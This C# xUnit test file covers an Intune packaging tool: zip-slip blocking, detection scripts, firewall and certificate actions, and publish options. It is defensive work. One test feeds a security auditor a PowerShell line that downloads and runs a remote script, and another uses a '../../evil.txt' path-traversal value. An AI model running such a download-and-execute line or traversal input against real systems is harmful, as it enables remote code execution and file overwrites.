using System;
using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Text;
using System.Text.Json;
using J365.IntunePSApp.Core;
using Xunit;

namespace J365.IntunePSApp.Tests;

/// <summary>
/// 3.0.8 features kept in 3.0.9: scripts without antivirus triggers, .7z templates and archives (zip-slip blocked),
/// composite Registry + File detection, 5 more ready-made actions, publication with exclusion group, uninstall intent,
/// Delivery Optimization priority and an explicit signature check, and the larger curated database. What 3.0.9 removed
/// or changed (offline suite, MSIX, kits, remediations, MSI wrapper, preview toolkit, score) is in Release309Tests.
/// </summary>
public class Release308Tests
{
    [Fact]
    public void Anti_false_positive_invariants_hold_across_source_and_embedded_scripts()
    {
        string sandbox = PackageBuilder.EmbeddedText("Sandbox-Test.ps1");
        string publish = PackageBuilder.EmbeddedText("Publish-ToIntune.ps1");
        Ps.AssertParses(sandbox);
        Ps.AssertParses(publish);
        Assert.True(Ps.IsAscii(sandbox));
        Assert.True(Ps.IsAscii(publish));

        // Never tamper with Windows Smart App Control / CI policies inside embedded scripts.
        Assert.DoesNotContain("VerifiedAndReputablePolicyState", sandbox);
        Assert.DoesNotContain("CiTool.exe", sandbox);

        // No EncodedCommand anywhere in source code.
        string srcRoot = Path.Combine(Repo.Root, "src", "IntunePSApp");
        foreach (var file in Directory.GetFiles(srcRoot, "*.cs", SearchOption.AllDirectories)
                     .Where(f => !f.Contains(@"\obj\") && !f.Contains(@"\bin\") && !f.Contains("/obj/") && !f.Contains("/bin/")))
        {
            string txt = File.ReadAllText(file);
            if (Path.GetFileName(file) == "SecurityAuditor.cs") continue; // rule regex names it to detect it
            Assert.DoesNotContain("-EncodedCommand", txt, StringComparison.OrdinalIgnoreCase);
            Assert.DoesNotContain("ping -n 2 127.0.0.1", txt, StringComparison.OrdinalIgnoreCase);
        }
    }

    [Fact]
    public void ArchiveHelper_extracts_zip_and_blocks_zip_slip()
    {
        using var tmp = new TempFolder();
        string zipPath = Path.Combine(tmp.Path, "sample.zip");
        using (var za = ZipFile.Open(zipPath, ZipArchiveMode.Create))
        {
            var e = za.CreateEntry("sub/hello.txt");
            using var sw = new StreamWriter(e.Open(), Encoding.UTF8);
            sw.Write("ok-308");
        }
        string outDir = Path.Combine(tmp.Path, "out");
        ArchiveHelper.ExtractToDirectory(zipPath, outDir);
        Assert.Equal("ok-308", File.ReadAllText(Path.Combine(outDir, "sub", "hello.txt")));

        Assert.Throws<InvalidDataException>(() => ArchiveHelper.ResolveSafePath(Path.GetFullPath(outDir) + Path.DirectorySeparatorChar, "../../evil.txt"));
    }

    [Fact]
    public void Composite_File_and_ProductCode_detection_scripts_parse_and_close_handles()
    {
        var sFile = Fakes.Settings();
        sFile.DetectionMethod = "File";
        sFile.DetectionFilePath = @"%ProgramFiles%\Contoso\app.exe";
        string detFile = ScriptGenerator.DetectionScript(sFile);
        Ps.AssertParses(detFile);
        Assert.True(Ps.IsAscii(detFile));
        Assert.Contains("$fv.ProductVersion", detFile);
        Assert.Contains("$base.Close()", detFile);

        var sCode = Fakes.Settings("MSI");
        sCode.DetectionMethod = "ProductCode";
        sCode.MsiProductCode = "{11111111-2222-3333-4444-555555555555}";
        string detCode = ScriptGenerator.DetectionScript(sCode);
        Ps.AssertParses(detCode);
        Assert.Contains("OpenSubKey('SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\' + $ProductCode)", detCode);

        var sComp = Fakes.Settings();
        sComp.DetectionMethod = "RegistryAndFile";
        sComp.DetectionNamePattern = "Contoso*";
        sComp.DetectionFilePath = @"%ProgramFiles%\Contoso\app.exe";
        string detComp = ScriptGenerator.DetectionScript(sComp);
        Ps.AssertParses(detComp);
        Assert.Contains("Test-Path -LiteralPath $FilePath -PathType Leaf", detComp);
        Assert.Contains("$dn -like $NamePattern", detComp);
    }

    [Fact]
    public void New_five_enterprise_actions_validate_and_render_clean_PowerShell()
    {
        Assert.True(ActionCatalog.All.Count >= 23);
        var s = Fakes.Settings();
        s.ExtraFiles.Add(@"C:\Src\corp.cer");
        s.ExtraFiles.Add(@"C:\Src\CorpSans.ttf");
        s.Actions.Add(new PackageAction { Type = "AddFirewallRule", Phase = "PostInstall", Params = { ["Name"] = "Contoso HTTPS", ["Direction"] = "Inbound", ["Action"] = "Allow", ["Protocol"] = "TCP", ["Port"] = "443" } });
        s.Actions.Add(new PackageAction { Type = "RemoveFirewallRule", Phase = "PostUninstall", Params = { ["Name"] = "Contoso HTTPS" } });
        s.Actions.Add(new PackageAction { Type = "InstallCertificate", Phase = "PreInstall", Params = { ["Source"] = "corp.cer", ["Store"] = "TrustedPublisher" } });
        s.Actions.Add(new PackageAction { Type = "InstallFont", Phase = "PostInstall", Params = { ["Source"] = "CorpSans.ttf", ["DisplayName"] = "Corp Sans" } });
        s.Actions.Add(new PackageAction { Type = "RemoveAppxPackage", Phase = "PreInstall", Params = { ["PackagePattern"] = "*Contoso.Store*" } });

        foreach (var a in s.Actions) Assert.Empty(ActionCatalog.Validate(a));
        string script = ScriptGenerator.DeployScript(Fakes.Template, s, "setup.exe");
        Ps.AssertParses(script);
        Assert.Contains("New-NetFirewallRule -DisplayName 'Contoso HTTPS'", script);
        Assert.Contains("-Protocol 'TCP' -LocalPort @('443')", script);
        // Removal by the exact name: -DisplayName of the cmdlet takes wildcards ([ ] * ?) and would remove other rules.
        Assert.Contains("Where-Object { $_.DisplayName -eq 'Contoso HTTPS' } | Remove-NetFirewallRule", script);
        Assert.Contains("Import-Certificate -FilePath $j365Cert -CertStoreLocation 'Cert:\\LocalMachine\\TrustedPublisher'", script);
        Assert.Contains("Corp Sans (TrueType)", script);
        Assert.Contains("Remove-AppxProvisionedPackage", script);
    }

    [Fact]
    public void SecurityAuditor_flags_risky_patterns_and_passes_clean_PSADT_scripts()
    {
        var clean = SecurityAuditor.AuditScriptText(ScriptGenerator.DeployScript(Fakes.Template, Fakes.Settings(), "setup.exe"));
        Assert.False(clean.HasErrors);
        Assert.Empty(clean.Findings);

        var risky = SecurityAuditor.AuditScriptText("Invoke-Expression (New-Object Net.WebClient).DownloadString('https://x.test/a.ps1')\nSet-ItemProperty 'HKCU:\\Software\\Test' -Name X -Value 1", "System");
        Assert.True(risky.HasErrors);
        Assert.Contains(risky.Findings, f => f.RuleId == "J365-SEC001");
        Assert.Contains(risky.Findings, f => f.RuleId == "J365-SEC004");
        Assert.Contains(risky.Findings, f => f.RuleId == "J365-SEC006");
    }

    [Fact]
    public void Intune_publish_options_and_BatchManifest_support_new_308_controls()
    {
        string publish = PackageBuilder.EmbeddedText("Publish-ToIntune.ps1");
        Assert.Contains("-ExcludeGroupId", publish);
        Assert.Contains("-DeliveryOptimizationPriority", publish);
        Assert.Contains("-EnforceSignatureCheck", publish);
        Assert.Contains("exclusionGroupAssignmentTarget", publish);
        Assert.Contains("ForEach-Object -ThrottleLimit 4 -Parallel", publish);

        var opt = new PublishOptions
        {
            TenantId = "contoso.onmicrosoft.com",
            ClientId = "11111111-2222-3333-4444-555555555555",
            AssignIntent = "uninstall",
            AssignTo = "Group",
            GroupId = "aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee",
            ExcludeGroupId = "99999999-8888-7777-6666-555555555555",
            DeliveryOptimizationPriority = "foreground",
            EnforceSignatureCheck = true
        };
        Assert.Null(IntunePublisher.Check(opt));
        string args = IntunePublisher.Arguments(@"C:\Pkg\Publish-ToIntune.ps1", opt);
        Assert.Contains("-AssignIntent uninstall", args);
        Assert.Contains("-ExcludeGroupId 99999999-8888-7777-6666-555555555555", args);
        Assert.Contains("-DeliveryOptimizationPriority foreground", args);
        Assert.Contains("-EnforceSignatureCheck", args);

        using var tmp = new TempFolder();
        string kitPath = Path.Combine(tmp.Path, "test.j365batch.json");
        var bo = new BatchOptions { CompanyName = "Contoso", Publish = true, IfExists = "Supersede", SupersedenceType = "Replace", AssignIntent = "required", AssignTo = "Group", GroupId = opt.GroupId, ExcludeGroupId = opt.ExcludeGroupId, SignScripts = true };
        BatchPackager.SaveManifest(kitPath, new[] { new BatchItem(new CatalogApp { Id = "7zip.7zip", Name = "7-Zip" }, null) }, bo, "Test Kit");
        var loaded = BatchPackager.LoadManifest(kitPath);
        Assert.True(loaded.Publish);
        Assert.True(loaded.SignScripts);
        Assert.Equal("Supersede", loaded.IfExists);
        Assert.Equal("Replace", loaded.SupersedenceType);
        Assert.Equal(opt.ExcludeGroupId, loaded.ExcludeGroupId);
    }

    [Fact]
    public void Curated_catalog_keeps_the_larger_database()
    {
        string root = Repo.Root;
        var curated = JsonSerializer.Deserialize<CuratedFile>(File.ReadAllText(Path.Combine(root, "catalog", "curated.json"), Encoding.UTF8), Json.Options);
        Assert.NotNull(curated?.Apps);
        Assert.True(curated.Apps.Count >= 240, $"Expected >= 240 curated apps, got {curated.Apps.Count}");
    }
}
